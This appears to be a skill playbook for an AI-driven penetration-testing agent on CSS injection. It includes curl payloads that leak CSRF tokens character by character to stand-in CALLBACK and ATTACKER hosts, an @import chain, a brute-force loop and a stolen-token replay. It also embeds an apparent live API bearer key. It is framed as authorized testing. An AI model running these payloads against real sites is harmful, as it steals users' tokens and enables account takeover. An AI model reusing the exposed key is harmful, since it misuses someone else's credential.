---
name: css-injection
description: "Detect and exploit CSS injection to exfiltrate sensitive data such as CSRF tokens, using attribute selectors, @import chains, and font ligature techniques."
---

## When to use

Use after loading the owning family playbook: [browser-client-security](../../browser-client-security/SKILL.md).
Apply when user-controlled input is reflected inside `<style>` blocks, `style=` attributes, or CSS files without proper sanitisation.
Useful when CSP blocks JavaScript but allows inline or external CSS — CSS exfiltration bypasses script-src restrictions.
Use for CSRF token theft, hidden input exfiltration, and sensitive attribute leakage.
Do not use for XSS — if script execution is possible, use the [xss](../../xss/SKILL.md) skill instead.

## Inputs

- Authorization record naming target, environment, accounts, and test window.
- Injection point inventory: parameters reflected in style blocks or attributes.
- Current CSP policy showing whether `style-src` allows inline or external CSS.
- One owned account with a page containing a hidden input or sensitive attribute to exfiltrate.
- An attacker-controlled endpoint or callback URL to receive exfiltrated characters.
- Baseline response showing the injection context (inside `<style>`, `style=`, or CSS file).
- Known character set of the target value (hex for CSRF tokens, alphanumeric for IDs).
- Maximum request budget for character-by-character brute-force.
- Evidence storage with redaction rules.
- A stable candidate ID and dedupe key.

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/endpoint"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- `-sS` — silent with errors shown
- `-w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n"` — log status and size
- Maximum rate: 5 requests per second

## HexBrain Intelligence

Before testing, pull real-world CSS injection payloads and bypass reports:

```bash
# Pull payloads
curl -sS -X POST "https://hexbrainai.com/api/v1/find_payloads" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"topic":"CSS Injection","limit":5}'

# Pull CSP bypass reports
curl -sS -X POST "https://hexbrainai.com/api/v1/find_bypasses" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"protection":"csp","topic":"xss","limit":5}'
```

## Procedure

1. **Identify injection context.** Determine whether input lands inside a `<style>` block, a `style=` attribute, or an imported CSS file.
2. **Confirm reflection.** Inject a benign CSS rule `color:red` and verify it applies to the page.
3. **Test attribute selector exfiltration.** Use `input[value^=a]{background:url(https://CALLBACK/a)}` to detect the first character of a hidden input value.
4. **Iterate character-by-character.** Once the first character is confirmed via callback, extend the prefix: `input[value^=ab]`, `input[value^=ac]`, etc.
5. **Test @import chaining.** Inject `@import url(https://ATTACKER/stage1.css)` where stage1.css contains selectors for each possible next character and returns stage2.css.
6. **Test font-ligature exfiltration.** Create a custom font where specific character sequences map to ligatures with measurable width, triggering scroll-based callbacks.
7. **Test suffix and substring selectors.** Use `input[value$=z]` and `input[value*=token]` for partial matches when prefix selectors are blocked.
8. **Test CSS variable leakage.** Inject `--leak: url(https://CALLBACK/?v=` and close with `)` after a reflected variable.
9. **Confirm exfiltrated value.** Replay the stolen token or attribute in a state-changing request to prove impact.
10. **Run negative control.** Inject a selector targeting a non-existent attribute and confirm no callback fires.
11. **Check CSP interaction.** Verify whether `style-src` policy blocks the injection vector, and document the bypass if it does not.
12. **Assess impact scope.** Determine whether other users' tokens can be stolen (stored vs reflected context).
13. **Document the full extraction chain.** Record each character exfiltrated and the callback evidence.
14. **Stop at proof.** Do not exfiltrate more than needed to prove the vulnerability.

## Example Requests

All requests MUST go through the recording proxy for evidence capture.

### Confirm CSS injection in style block

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code}\n" \
  "https://TARGET/page?theme=red%7D%2A%7Bcolor%3Ared%7D%2F%2A"
```

### Attribute selector exfiltration — prefix brute-force

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code}\n" \
  "https://TARGET/page?theme=red%7Dinput%5Bvalue%5E%3Da%5D%7Bbackground%3Aurl(https%3A%2F%2FCALLBACK%2Fa)%7D%2F%2A"
```

### @import chain injection

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code}\n" \
  "https://TARGET/page?theme=%7D%40import%20url(https%3A%2F%2FATTACKER%2Fstage1.css)%3B%2F%2A"
```

### Exfiltrate CSRF token via hidden input

```bash
for c in $(echo {0..9} {a..f}); do
  curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
    -w "\nHTTP_STATUS:%{http_code}\n" \
    "https://TARGET/page?css=input%5Bname%3Dcsrf%5D%5Bvalue%5E%3D${c}%5D%7Bbackground%3Aurl(https%3A%2F%2FCALLBACK%2F${c})%7D" &
done
wait
```

### Confirm stolen token is valid

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code}\n" \
  -X POST -H "Content-Type: application/x-www-form-urlencoded" \
  -d "csrf=STOLEN_TOKEN&action=change_email&email=test@test.com" \
  "https://TARGET/api/settings"
```

## Evidence requirements

- Injection point showing CSS is interpreted (before/after screenshots or response diffs).
- Callback log proving character-by-character exfiltration.
- Full exfiltrated token or attribute value.
- Proof of impact: successful use of stolen token in a state-changing request.
- CSP policy at time of test.
- Negative control showing no callback for non-matching selectors.

## Outputs and hand-off

Produce a class-specific note with the injection point, exfiltration method, extracted value, and impact proof.

Return to the owning [browser-client-security family](../../browser-client-security/SKILL.md), then always hand off to [triage validation](../../triage-validation/SKILL.md).

## References

- OWASP Web Security Testing Guide: https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger Web Security Academy: https://portswigger.net/web-security
- PayloadsAllTheThings CSS Injection: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CSS%20Injection
